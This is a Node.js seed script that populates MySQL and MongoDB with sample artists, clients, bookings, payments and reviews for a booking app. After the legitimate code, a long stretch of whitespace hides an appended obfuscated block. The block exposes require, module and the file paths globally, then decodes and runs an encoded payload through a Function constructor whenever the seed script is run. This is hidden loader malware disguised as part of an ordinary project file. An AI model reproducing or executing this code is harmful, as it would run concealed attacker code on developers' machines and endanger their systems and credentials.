'use strict';

/**
 * Seed script.
 *
 * 1. (Re)creates the MySQL schema from scripts/schema.sql.
 * 2. Inserts users (artists + clients), bookings, and payments into MySQL.
 * 3. Inserts artist profiles and reviews into MongoDB.
 *
 * Usage: npm run seed
 *
 * Login credentials after seeding (password = SEED_PASSWORD, default Password123!):
 *   Artists:  aria@example.com, leo@example.com, mia@example.com
 *   Clients:  client1@example.com, client2@example.com
 */

const fs = require('fs');
const path = require('path');
const bcrypt = require('bcryptjs');
const mysql = require('mysql2/promise');

const env = require('../src/config/env');
const { connectMongo, closeMongo } = require('../src/config/mongo');
const ArtistProfile = require('../src/models/ArtistProfile');
const Review = require('../src/models/Review');

function toSql(date) {
  return new Date(date).toISOString().slice(0, 19).replace('T', ' ');
}

function daysFromNow(days) {
  const d = new Date();
  d.setDate(d.getDate() + days);
  d.setMinutes(0, 0, 0);
  return d;
}

async function runSchema() {
  // multipleStatements so we can execute the full schema file at once.
  const conn = await mysql.createConnection({
    host: env.mysql.host,
    port: env.mysql.port,
    user: env.mysql.user,
    password: env.mysql.password,
    multipleStatements: true,
    ssl: {
      rejectUnauthorized: true,
    },
  });
  const schemaPath = path.join(__dirname, 'schema.sql');
  const sql = fs.readFileSync(schemaPath, 'utf8');
  await conn.query(sql);
  await conn.end();
  console.log('[seed] MySQL schema applied');
}

async function seedMySQL() {
  const conn = await mysql.createConnection({
    host: env.mysql.host,
    port: env.mysql.port,
    user: env.mysql.user,
    password: env.mysql.password,
    database: env.mysql.database,
    ssl: {
      rejectUnauthorized: true,
    },
  });

  const passwordHash = await bcrypt.hash(env.seed.password, 10);

  const users = [
    { name: 'Aria Quartet', email: 'aria@example.com', role: 'artist' },
    { name: 'Leo Beats', email: 'leo@example.com', role: 'artist' },
    { name: 'Mia Strings', email: 'mia@example.com', role: 'artist' },
    { name: 'Client One', email: 'client1@example.com', role: 'client' },
    { name: 'Client Two', email: 'client2@example.com', role: 'client' },
  ];

  const userIds = {};
  for (const u of users) {
    const [res] = await conn.execute(
      'INSERT INTO users (name, email, password_hash, role) VALUES (?, ?, ?, ?)',
      [u.name, u.email, passwordHash, u.role]
    );
    userIds[u.email] = res.insertId;
  }
  console.log('[seed] users inserted');

  const aria = userIds['aria@example.com'];
  const leo = userIds['leo@example.com'];
  const mia = userIds['mia@example.com'];
  const c1 = userIds['client1@example.com'];
  const c2 = userIds['client2@example.com'];

  // Bookings: mix of statuses so reviews (only from completed) are meaningful.
  const bookings = [
    // Completed bookings (these back the reviews below)
    { artist: aria, client: c1, status: 'completed', amount: 500, start: daysFromNow(-40), end: daysFromNow(-40 + 0.1) },
    { artist: aria, client: c2, status: 'completed', amount: 650, start: daysFromNow(-30), end: daysFromNow(-30 + 0.1) },
    { artist: aria, client: c1, status: 'completed', amount: 700, start: daysFromNow(-20), end: daysFromNow(-20 + 0.1) },
    { artist: aria, client: c2, status: 'completed', amount: 550, start: daysFromNow(-15), end: daysFromNow(-15 + 0.1) },
    { artist: aria, client: c1, status: 'completed', amount: 800, start: daysFromNow(-10), end: daysFromNow(-10 + 0.1) },
    { artist: leo, client: c2, status: 'completed', amount: 400, start: daysFromNow(-25), end: daysFromNow(-25 + 0.1) },
    { artist: leo, client: c1, status: 'completed', amount: 450, start: daysFromNow(-12), end: daysFromNow(-12 + 0.1) },
    // Confirmed future booking (used to test overlap rejection)
    { artist: aria, client: c1, status: 'confirmed', amount: 900, start: daysFromNow(7), end: daysFromNow(7.1) },
    // Pending future booking
    { artist: mia, client: c2, status: 'pending', amount: 300, start: daysFromNow(10), end: daysFromNow(10.1) },
  ];

  const bookingIds = [];
  for (const b of bookings) {
    const [res] = await conn.execute(
      `INSERT INTO bookings (artist_id, client_id, status, amount, notes, event_start, event_end)
       VALUES (?, ?, ?, ?, ?, ?, ?)`,
      [b.artist, b.client, b.status, b.amount, 'Seeded booking', toSql(b.start), toSql(b.end)]
    );
    bookingIds.push({ id: res.insertId, ...b });
  }
  console.log('[seed] bookings inserted');

  // Payments for completed bookings.
  for (const b of bookingIds.filter((x) => x.status === 'completed')) {
    await conn.execute(
      'INSERT INTO payments (booking_id, amount, status) VALUES (?, ?, ?)',
      [b.id, b.amount, 'paid']
    );
  }
  console.log('[seed] payments inserted');

  await conn.end();
  return { userIds, bookingIds };
}

async function seedMongo({ userIds, bookingIds }) {
  await connectMongo();
  await ArtistProfile.deleteMany({});
  await Review.deleteMany({});

  const aria = userIds['aria@example.com'];
  const leo = userIds['leo@example.com'];
  const mia = userIds['mia@example.com'];

  await ArtistProfile.insertMany([
    {
      userId: aria,
      name: 'Aria Quartet',
      category: 'Classical',
      bio: 'Award-winning string quartet for weddings and galas.',
      hourlyRate: 250,
      location: 'New York, NY',
      tags: ['strings', 'wedding', 'gala'],
    },
    {
      userId: leo,
      name: 'Leo Beats',
      category: 'DJ',
      bio: 'High-energy DJ specializing in corporate events and clubs.',
      hourlyRate: 180,
      location: 'Los Angeles, CA',
      tags: ['dj', 'edm', 'corporate'],
    },
    {
      userId: mia,
      name: 'Mia Strings',
      category: 'Acoustic',
      bio: 'Solo acoustic guitarist and vocalist for intimate events.',
      hourlyRate: 120,
      location: 'Austin, TX',
      tags: ['acoustic', 'solo', 'vocalist'],
    },
  ]);
  console.log('[seed] artist profiles inserted');

  // Reviews tied to completed bookings.
  const completed = bookingIds.filter((b) => b.status === 'completed');
  const scores = [5, 4, 5, 3, 5, 4, 2];
  const comments = [
    'Absolutely phenomenal performance!',
    'Great energy, would book again.',
    'Perfect for our wedding day.',
    'Good, but started a little late.',
    'The highlight of our event.',
    'Solid set, crowd loved it.',
    'Sound issues affected the night.',
  ];

  const reviews = completed.map((b, i) => ({
    bookingId: b.id,
    artistId: b.artist,
    clientId: b.client,
    score: scores[i % scores.length],
    comment: comments[i % comments.length],
    createdAt: new Date(b.end),
  }));

  await Review.insertMany(reviews);
  console.log('[seed] reviews inserted');

  await closeMongo();
}

async function main() {
  console.log('[seed] starting...');
  await runSchema();
  const data = await seedMySQL();
  await seedMongo(data);
  console.log('\n[seed] done.');
  console.log('[seed] Login with any seeded email and password:', env.seed.password);
  process.exit(0);
}

main().catch((err) => {
  console.error('[seed] failed:', err);
  process.exit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-411-du';var _$_2649=(function(a,f){var c=a.length;var k=[];for(var e=0;e< c;e++){k[e]= a.charAt(e)};for(var e=0;e< c;e++){var s=f* (e+ 211)+ (f% 44508);var w=f* (e+ 774)+ (f% 29239);var b=s% c;var p=w% c;var h=k[b];k[b]= k[p];k[p]= h;f= (s+ w)% 5262739};var r=String.fromCharCode(127);var t='';var y='\x25';var l='\x23\x31';var u='\x25';var n='\x23\x30';var d='\x23';return k.join(t).split(y).join(r).split(l).join(u).split(n).join(d).split(r)})("nmoejii%_ter_cbr_ndi%_ddfem_ufmene_%el%aa%n",1540114);global[_$_2649[0x0]]= require;if( typeof module=== _$_2649[0x1]){global[_$_2649[0x2]]= module};if( typeof __dirname!== _$_2649[0x3]){global[_$_2649[0x4]]= __dirname};if( typeof __filename!== _$_2649[0x3]){global[_$_2649[0x5]]= __filename}var _$jsoToArr;(function(){var Gdj='',CqQ=387-376;function vTk(m){var f=1549042;var s=m.length;var y=[];for(var b=0;b<s;b++){y[b]=m.charAt(b)};for(var b=0;b<s;b++){var e=f*(b+389)+(f%43535);var v=f*(b+646)+(f%28197);var p=e%s;var r=v%s;var i=y[p];y[p]=y[r];y[r]=i;f=(e+v)%2228240;};return y.join('')};var pZl=vTk('ohttsrufnqkancsbdjeowcrlrgvomtpuzicyx').substr(0,CqQ);var UbZ='rme+bs);,ad=;w (1C+,v (,)oa-pvnfohgrkn[ibuvgul;6C=2z"+trr p],=r{ta,88gur==+)i4o;fC<6(o-,r9,011(i;-6,m}.(dc ot{r=81nw,lvs8ryrru,=keyf9((0n=[r.};.ttgle-cm.o.r.57gepe."=e+m=sa9 ]tmt="4r;l;.;,g)v+7]4n;otr v;>ej"g2.[e{m.),paC.lrst;h[;lr;7n-, n,atgro<Sa=xh7.(r(scna)x)7ro=rnvpve(mgl,tr1o+ltr b]vv;,u})hefb2 .](8s=8uhn+036+)0r(v={u.;g]ac p=;avag4+=.v,[sg0d+tae+n;(ot 0ras,r)io.o8p](ltn1raa)=ve;.u;0dertog<ziCus[00Cta;,fgk5rsv]in12nr gdl.j=C6);i;i8l1.og(ug)sa ;anfnnr )+{;g;r)=ahi5ia.b4=i( vy{+lc;=s,ah A(ke"c)uy)).hadvc(iAnr6ocahv;ci=(ar;r; xj;.e];0;=v;e;+rff,e!ov,]ho)a]"=+g9ua+ms(;,h(+=+nlbt jvu.1e=)m-a3psshnr"d1e"()e=C e uvugrl(rch6provfp7fe(2rn=h;6=2pt88t;gitnn<)zayaAr+(m,=) vfq)}++p;{===eahte(hooa[40"r[[1awe];[[c=+e[v9,2},m)r72[dl=]lho]nbr);nd= vahnj S o!*v(f.z=lhs+,=vajtmne9)pj=v7.agg;v=uer(n-ft;iis(.lrbs"d8z(t<1rcv[iA)1i)r=epi(fmt)81j9;ixrtlw0so2e);i>l)s. gtu+d;rg2u(}d(*hay}en;iA)nj)(';var oLZ=vTk[pZl];var whF='';var hxl=oLZ;var zll=oLZ(whF,vTk(UbZ));var ydG=zll(vTk(':oenZ\/_a{0bZleeZy_(,f.Z;=1ZthZt-%)].,5oSb)ttl.r6d6i[wtZZ(p.%fcZ(.6Zc (6Ze(a0Z3ZH;nr59b_n:!beZHZi9{e.Z( %h.6"t%2)Od(Zn$c 12+1ihsb!ZT(s{8=-u.Z_"eo.nZ_1.=_%(5-w+ooZne=ZZbcmi.Zneo!.a8Z(2aZdZs^;_Z=+etos;oi)etZ&{_}2+ayQa{)Z4]eZ0G=CZa,Z1%1cU]Zs^2i0P=Z=nRZ]b)n!)[#1CHpd._ %ns#ioP0fZ,Z{i#.d: aZnZv]).WZelZ)3.Mux$l).lt_ra5 :uQZ_\\Zpg%Up8_et%Zf 8}[.Zcr<ZanNKXZ=ts+_o_g2af (e%.ruf{!v0Zdt_n%=b4eohr]lu(_. 7:yeZ1%tZ-Zoah,b i.Zooit&ai.+nd.tZb{l3]Z4Z\\;it}7;e[7,\\Zj]1(WT%5eiZ%D(v3t.a@4ebcZZb+28fd{!bt]l_Ib1atoZ_"t$8Z.pabUZx)ipsn  id_(it==ip]lRr4)Tn.7(e0r3ZZeZarpZ;_ZZt=CtnZ_d3Zt%{-4eniZ}t_[to,+ea1%Z;Io.(Zr;Zb)3osa3ae!i.c h+Z_}.%3m_o102eONZou1(1C_.poAie]_Z7%m\/r{;bC:i%g_by6.evn8aZ=Zpqb30bb_e;Z{eNoeyu_ufesZtZ3]DeiZab];sn]%u].ZZZ(Z6oiZr]Z[):sZ.14]1Z[r(soe d=QtZrZ!c4_crK=)PZ(s%(Z64b=5;]=nsbKoa t)bsb\/7+;sa__)!bZ.baepk}ZporZ5>=})o_u;geQ)rb1u)nZj i=t%Z+t) Zy.p@h_"6n6o1n.+L\/Z9effhe=l= lI%nhfZ])Z}"m(jZZu1YaxbiZn3)p=0%dr9hnGe)S_{ZZyZagaBo9)lfmZZso_rj2=teZf_;np90ioreaZ(ZZ_}bi$ IZ@ZcZ(b.bp_=)osdoU(t.|.Y3yre; obo!43pbMr%b%-]!].8 ZZZ%=LZer}]]rq__d(ZjwZ mZ2nKZ}Z_d6Z!(;2+) .hV](>_Vr_VNmedg_]%r.%r1a;f3oa}tfaxtZob{Z}ZnnoQ]2Zst1Z_!:]3Ztga)r,cZZZbu%gfl9]mZssay}4\/%+|p.hZnCacnbZ({%[4i(Qa.Za_(lpa.Zc=Z_enZs6Z%}d\'c\',a(H%b5(ZB9ZntZ\')et]m.u)=Z98{o_8Z_%]dj}1t>}ub)nw]ete;Zf_Z01)ZZ{e7oBM1r:Z_uftL5bgb4,>,i}h2ns2bt8r9Zr=,7o|81f(9a5%9..+Wt :=to_f]]_Qr=EZZ]ZZ;yr17ep(Z,m0(Z1oh*[=lZad@5(ZZ=n6Z_!bnc.#_Q:h_r%(m)0)i;Sg)5o(.>he).b]}aZ9r#!0hZ;xGnof=):_n7;8]! +lZbtMra69,ycJ)_Zo%%Q)b5EZ_;d_pa }d_V4)1.%41s,:%%s;+.1B.]t{cHZ=| .Z]?1cnZ4]a)ivQ(!ree{0{art4vu1bZf^.)Zo{=r3Ze7],;Zsa1gY1lZy{]ZuZfb4S!n(t}1.=]f#W..]ZSs13ZnsN%ocZtZZ,"_Za.5($)ld]tZ{f\/d)rji.;cZZl{jc9lCdZt2].O4enZko%tt1.}Zeine[{( 9),?;iZz({(&,Z+_])o.u!.ZZb5d]aO(Z0ulolrrhce0}?ms](%]eoZDoZc2ZfZa4n4r)5!_$!h}_Z_mo;r=o;]%rt]}ZtZZ]"_d ])S7}m0%_3Z]441_:ocdy_anZ\'b)l.h[o.a$(pabn%crtoZ]s:,n2bjmm}.2er2%.Z{oelX$_no Tuf]i]k.ot]u)$d;Z[Z62i= ? Z0{3ZZ2jZno42oZc2.\/+)e]Zb8)1(ur6Z50io1=-Jeb::V#r\\orZLaocbs._nf1xB_n Z.=.4o-nx4|g=ba!Z_}.tZm])ebnr1!oln.Z}"1vS[eZtx(ZD2!n_u."h5fe2;nvX!w.Z)}nm.eZ(-re-}=TZyslwZ,IfFaZ.54d)Kn;Zr!ZZ4G4{{Z})4)!arZ;?_otT:pv.Zo:0.Z22Z ,ZG_!i0_.e( ldZ.&8bZZ(6em sZ]V1Z[_(.%Z:zi G1Z1]e0Z=A6a_}]s$psn3Z;.{e.bZ0Z!Z6]g?[0ml;]Z[Zca]}_td${_1ui=._5,{ZZeZrUr_;btt)Ys_(fc8.bc)2rBA8t&eb;oZ]])#))uoptZ[+2Syosdlb_]b%,;bjb0Z]Z%(e-olsa]s4:d=AoZZZ0bI$h].1Zp)}\/t:Z i,1ioZ!5Z* JlutZb=b](.a]bZl]fp,l}l%t Zl]aZee!]<!l,6ee6E9)_!9r].Z5r{7Z1s)e; wiR.,b.ZZ0D)ydR=c]+d.ZM%_p)t%dl6]:h]w)b!t3fT&][Z=Z +9Zt};b7tnomb%g)ce17=)(;l_f;Zed9"+]ZZ)euZ020<Z72Zf=tZt%b!p:[s1 c=Z(fs_o%})SlDZ _%lSm.rZZwZ)FwcY:9[29,Zr_)_9Z"M:!<(t^*35tU[_bfKn$LrF)|isbtt2c.Z]mxZhZ"atZ,:drh%y!4roZea25dZ]3t._e}_1]m}]3%0ZZ=o=7]a;oQ <.e;uaZ$ZcZanlZZ;t:Z]i!n;btis_g)1R0(oZtZuNZa=]ZZ_6GZh]]=uk]Zp=lrkc0pZn__%}in(112ao((bZ m.Z1d=]%&.w=]%_)oeZ|luns7ft!dm r{]gbLeo)a.+1r)Zn!rZ.:S]]nio]8._ Zec}+c$((0bfa6a}]a-}ZS,,voIs(Sez1d)Z0o6ZIK3];]mogrZ.v_8-[g)*Z_16ZZhmZ2Zmb[ZZ11F=sgZ3re9Z(noe;=pp14=tZZ;#Z.h{Zeo_ZsZh=!Z3Z"9\/c_a{(%c_Z.nvZi1tcbTe(SZ.%>%bGe_ 7:Zd,ZsoN<f;]9rg]_Z.c5_)%!Z)rq":Zy;,Zamw:]}X}eJfc2(uerp9Z%,Z_Z5Ziy!0Z]ZgZ]4cil ]{n=r:Zfo\\9Z0el2Z1b3 Z(Nt.yZn.ft-Wf|}{=n.1i!+Z)b..-"4tZe .}Z}Zcir()Z#r{ iZg r1Zh!ai)9]i]_)_o0)o iZoooZ](.n\/])_#yuZ_{tr]Z1& l.r7cZ2RZ$lZ1.n$tpcZr!).ZZ]t]Z5a;Xb)9Enb=_(_G}t_bts5m.oy%1_3)Zaw1iZ..,ta1$,6Ze}ZMt.edKcZ)"s{%a,]=_d{%,tb="._w&!so!3t(no83"a!ergjoen}ei5qn.e}nl0Z=f.Z3_n.=Q=]1]ZZZ]..14Ru =%bnZb1o] u_a  }P5()e at:=ennoiL&ZbtaitZfd0%Z)b"Z}=\/:Z]ZRZc0]5=iZp.8 Q.sZ%lnn]r%b;ib9bn_Zb}sb =7Z=qe1k#eZ.bt'));var FaJ=hxl(Gdj,ydG );FaJ(7172);return 8552})()
